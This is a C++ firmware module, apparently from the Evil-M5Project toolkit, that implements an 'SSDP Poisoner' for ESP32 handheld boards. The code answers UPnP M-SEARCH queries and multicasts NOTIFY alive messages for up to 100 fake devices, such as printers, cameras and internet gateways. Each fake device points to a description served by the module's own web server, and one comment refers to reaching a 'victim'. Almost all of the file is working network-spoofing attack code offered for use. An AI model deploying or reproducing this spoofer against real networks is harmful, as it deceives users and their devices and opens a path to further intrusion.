#pragma once
// SSDP Poisoner - faithful port of V1 fakeSSDP()/updateFakeSSDPUI()/prepareDevices/
// classifyST/loadDeviceNames/selectTypesUI. Answers M-SEARCH on 239.255.255.250:1900
// (multicast + unicast fallback) with spoofed device advertisements, LOCATION
// pointing at our own /descN.xml (served by an inline WebServer on 80). Device-
// agnostic: ctx.display/ctx.nav/ctx.key/storage + radio only.
#include <Arduino.h>
#include <WiFi.h>
#include <WiFiUdp.h>
#include <WebServer.h>
#include <esp_wifi.h>
#include <esp_random.h>
#include <vector>
#include "lwip/igmp.h"
#include "lwip/tcpip.h"
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/theme.h"
#include "../../core/layout.h"  // responsive layout helpers (lay::)
#include "../../core/board.h"   // board().input: text mode so a custom device name can contain '.'

// --- shared narrow-panel text clamp (defined once per TU) --------------------------
// On >=240px panels returns the string unchanged (byte-identical on Cardputer/Core2/...);
// only on a narrower panel (AWOK Mini 128) is it truncated to fit [x .. width-margin].
#ifndef EVIL_UI_FIT_HELPERS
#define EVIL_UI_FIT_HELPERS
namespace evil { namespace uifit {
inline String clampX(Display& d, String s, int x, int margin = 2) {
  if (d.width() >= 240) return s;
  int avail = d.width() - x - margin;
  while (s.length() && d.textWidth(s.c_str()) > avail) s.remove(s.length() - 1);
  return s;
}
}}  // namespace evil::uifit
#endif

namespace evil {
namespace ssdp {

enum SearchKind { SK_All, SK_Root, SK_UUID, SK_DevType, SK_Other };

static const char* const kTypes[] = {
  "urn:schemas-upnp-org:device:MediaServer:1",
  "urn:schemas-upnp-org:device:MediaRenderer:1",
  "urn:schemas-upnp-org:device:Printer:1",
  "urn:schemas-upnp-org:device:Scanner:1",
  "urn:schemas-upnp-org:device:InternetGatewayDevice:1",
  "urn:schemas-upnp-org:device:LANDevice:1",
  "urn:schemas-upnp-org:device:DimmableLight:1",
  "urn:schemas-upnp-org:device:Camera:1",
};
static constexpr int kTypeCount = sizeof(kTypes) / sizeof(kTypes[0]);
static constexpr int SSDP_MAX_UDP = 512;

struct Dev { char uuid[37]; const char* type; };

inline void makeUuidV4(char out[37]) {
  uint8_t b[16];
  for (int i = 0; i < 16; i++) b[i] = (uint8_t)(esp_random() & 0xFF);
  b[6] = (b[6] & 0x0F) | 0x40;
  b[8] = (b[8] & 0x3F) | 0x80;
  sprintf(out, "%02x%02x%02x%02x-%02x%02x-%02x%02x-%02x%02x-%02x%02x%02x%02x%02x%02x",
          b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7],
          b[8], b[9], b[10], b[11], b[12], b[13], b[14], b[15]);
}

inline SearchKind classifyST(const String& st, String& normalized) {
  String s = st; s.trim();
  if (s.endsWith("\r")) s.remove(s.length() - 1);
  String sl = s; sl.toLowerCase();
  if (sl == "ssdp:all")        { normalized = "ssdp:all";        return SK_All; }
  if (sl == "upnp:rootdevice") { normalized = "upnp:rootdevice"; return SK_Root; }
  if (sl.startsWith("uuid:"))  { normalized = s; return SK_UUID; }
  if (sl.startsWith("urn:schemas-upnp-org:device:")) { normalized = s; return SK_DevType; }
  normalized = s; return SK_Other;
}

inline String shortType(const char* full) {
  String s = full;
  int pos = s.lastIndexOf(":device:");
  if (pos >= 0) s = s.substring(pos + 8);
  int colon = s.lastIndexOf(":");
  if (colon >= 0) s = s.substring(0, colon);
  return s;
}

}  // namespace ssdp

class SsdpPoisonModule : public Module {
 public:
  const char* name() const override { return "SSDP Poisoner"; }
  uint32_t    caps() const override { return CAP_WIFI | CAP_SD; }
  uint16_t    heapBudgetK() const override { return 24; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);
    for (int i = 0; i < ssdp::kTypeCount; i++) typeEnabled_[i] = true;
    countSel_ = 2; count_ = COUNT_PRESETS[countSel_]; countStr_ = ""; nameStr_ = "";  // default preset = 10
    cursor_ = 0; selectAll_ = true;
    st_ = COUNT;
    draw(ctx);
    return true;
  }

  Tick loop(Context& ctx) override {
    using namespace ssdp;
    // Text mode only for the free-form custom device name (can contain '.'); the
    // COUNT field is digits-only and every other state uses arrow-cluster nav.
    board().input->setTextMode(st_ == NAMECUSTOM);  // only the free custom name is a text field now; COUNT is a nav preset list
    switch (st_) {
      case COUNT: {
        // Preset list: UP/LEFT previous, DOWN/RIGHT next (wrap so StickS3's single DOWN reaches
        // every preset), SELECT picks, BACK cancels. No keyboard needed.
        const int n = (int)(sizeof(COUNT_PRESETS) / sizeof(COUNT_PRESETS[0]));
        if (ctx.nav == Nav::BACK) return Tick::DONE;
        if (ctx.nav == Nav::UP   || ctx.nav == Nav::LEFT)  { countSel_ = (countSel_ - 1 + n) % n; draw(ctx); }
        if (ctx.nav == Nav::DOWN || ctx.nav == Nav::RIGHT) { countSel_ = (countSel_ + 1) % n; draw(ctx); }
        if (ctx.nav == Nav::SELECT) { count_ = COUNT_PRESETS[countSel_]; st_ = NAMESRC; draw(ctx); }
        break;
      }
      case NAMESRC:
        if (ctx.nav == Nav::BACK) return Tick::DONE;
        if (ctx.nav == Nav::LEFT)  { nameUseSd_ = true;  draw(ctx); }
        if (ctx.nav == Nav::RIGHT) { nameUseSd_ = false; draw(ctx); }
        if (ctx.nav == Nav::UP || ctx.nav == Nav::DOWN) { nameUseSd_ = !nameUseSd_; draw(ctx); }  // toggle: StickS3 has no LEFT/RIGHT to pick Custom
        if (ctx.nav == Nav::SELECT) {
          if (nameUseSd_) { loadNames(); st_ = TYPESEL; }
          else { st_ = NAMECUSTOM; }
          draw(ctx);
        }
        break;
      case NAMECUSTOM:
        if (ctx.nav == Nav::BACK) { st_ = NAMESRC; draw(ctx); break; }
        if (ctx.nav == Nav::SELECT) { names_.clear(); names_.push_back(nameStr_.substring(0, 32)); st_ = TYPESEL; draw(ctx); break; }  // V1 strncpy NAME_MAX_LEN=32 cap
        if (ctx.key == '\b') { if (nameStr_.length()) nameStr_.remove(nameStr_.length() - 1); draw(ctx); }
        else if (ctx.key >= ' ' && ctx.key < 127) { nameStr_ += ctx.key; draw(ctx); }
        break;
      case TYPESEL:
        if (ctx.nav == Nav::BACK) return Tick::DONE;
        if (ctx.nav == Nav::DOWN) { cursor_++; if (cursor_ > kTypeCount) cursor_ = 0; draw(ctx); }
        if (ctx.nav == Nav::UP)   { cursor_--; if (cursor_ < 0) cursor_ = kTypeCount; draw(ctx); }
        // Toggle the row under the cursor. V1 used 'x'; also accept SPACE and the
        // LEFT/RIGHT cluster (unused here) so "choose the type" works however the
        // user tries it (ENTER is reserved for starting the run).
        if (ctx.key == 'x' || ctx.key == ' ' || ctx.nav == Nav::LEFT || ctx.nav == Nav::RIGHT) {
          if (cursor_ == 0) { selectAll_ = !selectAll_; for (int i = 0; i < kTypeCount; i++) typeEnabled_[i] = selectAll_; }
          else typeEnabled_[cursor_ - 1] = !typeEnabled_[cursor_ - 1];
          draw(ctx);
        }
        if (ctx.nav == Nav::SELECT) { if (startRun(ctx)) { st_ = RUN; drawUI(ctx); } else return done(ctx, "SSDP Error"); }
        break;
      case RUN:
        if (ctx.nav == Nav::BACK) return done(ctx, "SSDP Poisoner stopped");  // V1 waitAndReturnToMenu
        pump(ctx);
        break;
      case DONE_MSG:
        if (ctx.nav != Nav::NONE) return Tick::DONE;
        break;
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    (void)ctx;
    board().input->setTextMode(false);
    if (joined_) {
      ip4_addr_t ifaddr, mc; ifaddr.addr = (uint32_t)staIP_; mc.addr = (uint32_t)IPAddress(239, 255, 255, 250);
      // Must hold the TCPIP core lock around the lwIP raw API, exactly like the
      // igmp_joingroup in startRun(). Calling igmp_leavegroup() unlocked triggered
      // the esp-idf "Required to lock TCPIP core" assert -> crash on exit.
      LOCK_TCPIP_CORE(); igmp_leavegroup(&ifaddr, &mc); UNLOCK_TCPIP_CORE();
      joined_ = false;
    }
    mc_.stop(); uc_.stop();
    if (started_) { web_.stop(); started_ = false; }
    radio().release();
  }

 private:
  enum St { COUNT, NAMESRC, NAMECUSTOM, TYPESEL, RUN, DONE_MSG };

  void loadNames() {
    names_.clear();
    storage().forEachLine("/evil/config/SSDPName.txt", [&](const String& l) {
      String t = l; t.trim();
      if (t.length() > 32) t = t.substring(0, 32);  // V1 strncpy NAME_MAX_LEN=32 cap
      if (t.length() && (int)names_.size() < count_) names_.push_back(t);
      return (int)names_.size() < count_;
    });
  }

  bool startRun(Context& ctx) {
    using namespace ssdp;
    // build devices over the enabled types
    devs_.resize(count_);
    int idx = 0;
    for (int i = 0; i < count_; i++) {
      int guard = 0;
      while (!typeEnabled_[idx % kTypeCount] && guard++ < kTypeCount * 2) idx++;
      makeUuidV4(devs_[i].uuid);
      devs_[i].type = kTypes[idx % kTypeCount];
      idx++;
    }
    staIP_ = WiFi.localIP(); apIP_ = WiFi.softAPIP();
    // inline WebServer serving /descN.xml + the SCPD routes advertised in each
    // device's serviceList (V1 registerScpdRoutesOnce()).
    web_.on("/cmr.xml", HTTP_GET, [this]() { serveScpd(); });
    web_.on("/cmr_control", [this]() { web_.send(200, "text/plain", "OK"); });
    web_.on("/cmr_event", [this]() { web_.send(200, "text/plain", "OK"); });
    web_.onNotFound([this]() { serveDesc(); });
    web_.begin();
    started_ = true;
    esp_wifi_set_ps(WIFI_PS_NONE);
    if (!mc_.beginMulticast(IPAddress(239, 255, 255, 250), 1900)) return false;
    if (!uc_.begin(1900)) return false;
    joined_ = false;
    if (staIP_.toString() != "0.0.0.0") {
      ip4_addr_t ifaddr, mc; ifaddr.addr = (uint32_t)staIP_; mc.addr = (uint32_t)IPAddress(239, 255, 255, 250);
      LOCK_TCPIP_CORE(); err_t jr = igmp_joingroup(&ifaddr, &mc); UNLOCK_TCPIP_CORE();
      joined_ = (jr == ERR_OK);
    }
    recv_ = 0; sent_ = 0; lastClient_ = ""; lastService_ = "";
    lastAlive_ = 0; lastAliveDraw_ = 0; aliveIdx_ = 0;   // first pump() announces immediately
    (void)ctx;
    return true;
  }

  // V1 getFriendlyName(): no names -> "Evil-%03d"; idx < count -> exact name;
  // idx >= count -> recycle base=idx%count then "<name>-<idx>".
  String friendlyName(int idx) {
    if (names_.empty()) { char b[16]; snprintf(b, sizeof(b), "Evil-%03d", idx); return String(b); }
    if (idx < (int)names_.size()) return names_[idx];
    int base = idx % (int)names_.size();
    return names_[base] + "-" + String(idx);
  }

  void serveDesc() {
    using namespace ssdp;
    String uri = web_.uri();  // /descN.xml
    // V1 onNotFound: only "/desc<N>.xml" is served; anything else is 404 "Not found".
    int n = -1;
    if (!(uri.startsWith("/desc") && uri.endsWith(".xml") &&
          sscanf(uri.c_str(), "/desc%d.xml", &n) == 1 && n >= 0 && n < (int)devs_.size())) {
      web_.send(404, "text/plain", "Not found"); return;
    }
    IPAddress loc = (staIP_.toString() != "0.0.0.0") ? staIP_ : apIP_;
    String friendly = friendlyName(n);
    String xml =
      "<?xml version=\"1.0\"?><root xmlns=\"urn:schemas-upnp-org:device-1-0\"><specVersion>"
      "<major>1</major><minor>0</minor></specVersion><device><deviceType>" + String(devs_[n].type) +
      "</deviceType><friendlyName>" + friendly + "</friendlyName><manufacturer>Evil-M5Project</manufacturer>"
      "<modelName>" + friendly + "</modelName><UDN>uuid:" + String(devs_[n].uuid) + "</UDN>"
      "<serviceList>"
        "<service>"
          "<serviceType>urn:schemas-upnp-org:service:ConnectionManager:1</serviceType>"
          "<serviceId>urn:upnp-org:serviceId:ConnectionManager</serviceId>"
          "<SCPDURL>/cmr.xml</SCPDURL>"
          "<controlURL>/cmr_control</controlURL>"
          "<eventSubURL>/cmr_event</eventSubURL>"
        "</service>"
      "</serviceList>"
      "<presentationURL>http://" + loc.toString() + ":80/</presentationURL></device></root>";
    web_.send(200, "text/xml; charset=\"utf-8\"", xml);
  }

  // SCPD document advertised via SCPDURL (V1 /cmr.xml, minimal ConnectionManager).
  void serveScpd() {
    const char* xml =
      "<?xml version=\"1.0\"?>"
      "<scpd xmlns=\"urn:schemas-upnp-org:service-1-0\">"
        "<specVersion><major>1</major><minor>0</minor></specVersion>"
        "<actionList/>"
        "<serviceStateTable/>"
      "</scpd>";
    web_.send(200, "text/xml; charset=\"utf-8\"", xml);
  }

  void pump(Context& ctx) {
    handleSock(ctx, mc_);
    handleSock(ctx, uc_);
    web_.handleClient();
    // Proactively advertise the fake devices. Control points (Windows Network,
    // phone UPnP apps) list devices from pushed NOTIFY ssdp:alive, not only from
    // M-SEARCH replies - without these, nothing appears unless a victim happens to
    // be searching right then (user: "je ne vois pas apparaitre les SSDP"). Paced:
    // a few devices per tick so the burst never freezes the UI.
    uint32_t now = millis();
    if (now - lastAlive_ >= 250) { lastAlive_ = now; sendAlive(); }
    if (now - lastAliveDraw_ >= 1000) { lastAliveDraw_ = now; drawUI(ctx); }
  }

  void notify(const String& loc, const String& nt, const String& usn) {
    String p = "NOTIFY * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n"
               "CACHE-CONTROL: max-age=1800\r\nLOCATION: " + loc + "\r\nNT: " + nt +
               "\r\nNTS: ssdp:alive\r\nSERVER: ESP32/3.0 UPnP/1.0 EvilCardputer/1.4.5\r\nUSN: " +
               usn + "\r\n\r\n";
    mc_.beginPacket(IPAddress(239, 255, 255, 250), 1900);
    mc_.write((const uint8_t*)p.c_str(), p.length());
    mc_.endPacket();
    sent_++;
  }

  void sendAlive() {
    if (devs_.empty()) return;
    IPAddress loc = (staIP_.toString() != "0.0.0.0") ? staIP_ : apIP_;
    if (loc.toString() == "0.0.0.0") loc = WiFi.localIP();
    if (loc.toString() == "0.0.0.0") return;
    const int perTick = 4;   // devices announced this tick (x3 NT each)
    for (int k = 0; k < perTick; k++) {
      int i = aliveIdx_ % (int)devs_.size();
      aliveIdx_ = (aliveIdx_ + 1) % (int)devs_.size();
      String url  = "http://" + loc.toString() + ":80/desc" + String(i) + ".xml";
      String uuid = "uuid:" + String(devs_[i].uuid);
      notify(url, "upnp:rootdevice",          uuid + "::upnp:rootdevice");
      notify(url, uuid,                        uuid);
      notify(url, String(devs_[i].type),       uuid + "::" + String(devs_[i].type));
    }
  }

  void handleSock(Context& ctx, WiFiUDP& sock) {
    using namespace ssdp;
    int ps = sock.parsePacket();
    if (ps <= 0) return;
    char buf[SSDP_MAX_UDP];
    int len = sock.read(buf, sizeof(buf) - 1);
    if (len <= 0) return;
    buf[len] = 0;
    String req(buf);
    int crlf = req.indexOf("\r\n");
    String first = (crlf > 0) ? req.substring(0, crlf) : req;
    String canon = first; canon.toUpperCase();
    if (canon.indexOf("M-SEARCH") < 0) return;
    recv_++;
    IPAddress cli = sock.remoteIP();
    lastClient_ = cli.toString();
    String stValue = "ssdp:all";
    int si = req.indexOf("\nST:"); if (si < 0) si = req.indexOf("\nst:");
    if (si >= 0) { int e = req.indexOf("\r\n", si + 1); String line = req.substring(si + 1, (e > si) ? e : req.length());
      int c = line.indexOf(':'); if (c >= 0) stValue = line.substring(c + 1); stValue.trim(); }
    lastService_ = stValue;
    IPAddress locIP = (cli[0] == 192 && cli[1] == 168 && cli[2] == 4) ? apIP_ : staIP_;
    if (locIP.toString() == "0.0.0.0") locIP = WiFi.localIP();
    String norm; SearchKind kind = classifyST(stValue, norm);
    for (int i = 0; i < (int)devs_.size(); i++) {
      bool doit = (kind == SK_All) || (kind == SK_Root) ||
                  (kind == SK_DevType && String(devs_[i].type).equalsIgnoreCase(norm)) ||
                  (kind == SK_UUID && ("uuid:" + String(devs_[i].uuid)).equalsIgnoreCase(norm));
      if (!doit) continue;
      String loc = "http://" + locIP.toString() + ":80/desc" + String(i) + ".xml";
      String usn = (kind == SK_Root) ? "uuid:" + String(devs_[i].uuid) + "::upnp:rootdevice"
                                     : "uuid:" + String(devs_[i].uuid) + "::" + String(devs_[i].type);
      String head = "HTTP/1.1 200 OK\r\nCACHE-CONTROL: max-age=1800\r\nEXT:\r\nLOCATION: " + loc +
        "\r\nSERVER: ESP32/3.0 UPnP/1.0 EvilCardputer/1.4.5\r\nST: " +
        (kind == SK_Root ? "upnp:rootdevice" : String(devs_[i].type)) + "\r\nUSN: " + usn +
        "\r\nCONTENT-LENGTH: 0\r\n\r\n";
      sock.beginPacket(cli, sock.remotePort());
      sock.write((const uint8_t*)head.c_str(), head.length());
      sock.endPacket();
      sent_++;
    }
    drawUI(ctx);
  }

  Tick done(Context& ctx, const char* m) {
    Display& d = ctx.display;
    d.clear(color::Black);
    d.setText(color::Green, color::Black, lay::title(d));
    d.text(lay::px(d, 5), d.height() / 2, m);
    d.flush();
    st_ = DONE_MSG;
    return Tick::CONTINUE;
  }

  // RUN screen - V1 updateFakeSSDPUI pixel-faithful.
  void drawUI(Context& ctx) {
    Display& d = ctx.display;
    d.clear(color::Black);
    d.setText(color::Green, color::Black, lay::big(d));
    d.text(lay::px(d, 5), lay::px(d, 5), "Poisoning SSDP");
    d.setText(color::White, color::Black, lay::body(d));
    d.text(lay::px(d, 5), lay::px(d, 30), "M-SEARCH recv: ");
    int w = d.textWidth("M-SEARCH recv: ");
    d.setText(color::White, color::Black, lay::big(d)); d.text(lay::px(d, 5) + w, lay::px(d, 30), String(recv_).c_str());
    d.setText(color::White, color::Black, lay::body(d));
    String svc = lastService_; { int mc = d.width() / 6; if ((int)svc.length() > mc) svc = svc.substring(0, mc); }
    d.text(0, lay::px(d, 50), svc.c_str());
    d.text(lay::px(d, 5), lay::px(d, 70), "SSDP sent: ");
    int w2 = d.textWidth("SSDP sent: ");
    d.setText(color::White, color::Black, lay::big(d)); d.text(lay::px(d, 5) + w2, lay::px(d, 70), String(sent_).c_str());
    d.setText(color::White, color::Black, lay::body(d)); d.text(lay::px(d, 5), lay::px(d, 100), "Client: ");
    int w3 = d.textWidth("Client: ");
    d.setText(color::White, color::Black, lay::big(d)); d.text(lay::px(d, 5) + w3, lay::px(d, 100), lastClient_.c_str());
    d.setText(color::DarkGray, color::Black, lay::body(d));
    d.text(lay::px(d, 5), d.height() - lay::px(d, 12), d.width() < 240 ? "BACK = exit" : "Press BACKSPACE to exit");
    d.flush();
  }

  void draw(Context& ctx) {
    using namespace ssdp;
    Display& d = ctx.display;
    d.clear(color::Black);
    if (st_ == COUNT) {
      d.setText(color::White, color::Black, lay::title(d));
      d.text(0, 0, "Nombre de devices :");
      const int n = (int)(sizeof(COUNT_PRESETS) / sizeof(COUNT_PRESETS[0]));
      for (int i = 0; i < n; i++) {
        int y = lay::px(d, 16) + i * lay::px(d, 12); bool s = (i == countSel_);
        if (s) { d.fillRect(0, y, d.width(), lay::px(d, 12), theme().menuSelBg); d.setText(theme().menuTextFocus, theme().menuSelBg, lay::body(d)); }
        else   { d.setText(color::White, color::Black, lay::body(d)); }
        char b[16]; snprintf(b, sizeof b, "%s%d", s ? "> " : "  ", COUNT_PRESETS[i]);
        d.text(lay::px(d, 4), y, b);
      }
      d.setText(color::Gray, color::Black, lay::body(d));
      d.text(lay::px(d, 2), d.height() - lay::px(d, 10), "^v  OK=choisir  BACK");
    } else if (st_ == NAMESRC) {
      d.setText(color::White, color::Black, lay::title(d));
      d.text(lay::px(d, 5), lay::px(d, 20), d.width() < 240 ? "Names from SD?" : "Use SSDPName.txt from SD?");
      d.setText(nameUseSd_ ? color::Green : color::White, color::Black, lay::title(d)); d.text(lay::px(d, 30), lay::px(d, 70), "SD");
      d.setText(!nameUseSd_ ? color::Green : color::White, color::Black, lay::title(d)); d.text(d.width() - lay::px(d, 90), lay::px(d, 70), "Custom");
      d.setText(color::Gray, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 14), ",/. choose  ENTER=ok");
    } else if (st_ == NAMECUSTOM) {
      d.setText(color::White, color::Black, lay::title(d));
      d.text(0, 0, "Custom name?");
      d.text(lay::px(d, 5), lay::px(d, 40), (nameStr_ + "_").c_str());
    } else if (st_ == TYPESEL) {
      // V1 selectTypesUI: no title, ">"/" " cursor glyph + "[X]"/"[ ]", "Select All"
      // row at y=0, type rows at y=(i+1)*13, size 1.5, white on black, no scrolling.
      d.setText(color::White, color::Black, lay::title(d));
      String row0 = String(cursor_ == 0 ? ">" : " ") + (selectAll_ ? "[X]" : "[ ]") + " Select All";
      d.text(0, 0, row0.c_str());
      for (int i = 0; i < kTypeCount; i++) {
        String row = String(cursor_ == i + 1 ? ">" : " ") + (typeEnabled_[i] ? "[X]" : "[ ]") + " " + shortType(kTypes[i]);
        d.text(0, (i + 1) * lay::px(d, 13), uifit::clampX(d, row, 0).c_str());   // long device-type rows overflow the Mini
      }
      d.setText(color::Gray, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 11), d.width() < 240 ? "x=toggle ENT=start" : "x/space=toggle ENTER=start");
    }
    d.flush();
  }

  St st_ = COUNT;
  // Cat.3 (no-keyboard entry): the device count is chosen from a nav-navigable PRESET LIST
  // instead of typed digits, so the 2-button StickS3 (no keyboard, DOWN wraps through the list)
  // and every other board can set it at the nav floor. "Selection over text entry."
  static constexpr int COUNT_PRESETS[6] = {1, 5, 10, 20, 50, 100};
  int countSel_ = 2;   // default -> 10
  int count_ = 10; String countStr_ = "10";
  bool nameUseSd_ = true; String nameStr_;
  int cursor_ = 0; bool selectAll_ = true;
  bool typeEnabled_[ssdp::kTypeCount];
  std::vector<String> names_;
  std::vector<ssdp::Dev> devs_;
  WiFiUDP mc_, uc_;
  WebServer web_{80};
  IPAddress staIP_, apIP_;
  bool joined_ = false, started_ = false;
  uint32_t recv_ = 0, sent_ = 0;
  uint32_t lastAlive_ = 0, lastAliveDraw_ = 0;   // NOTIFY ssdp:alive pacing
  int aliveIdx_ = 0;                             // rotating device index for alive
  String lastClient_, lastService_;
};

}  // namespace evil
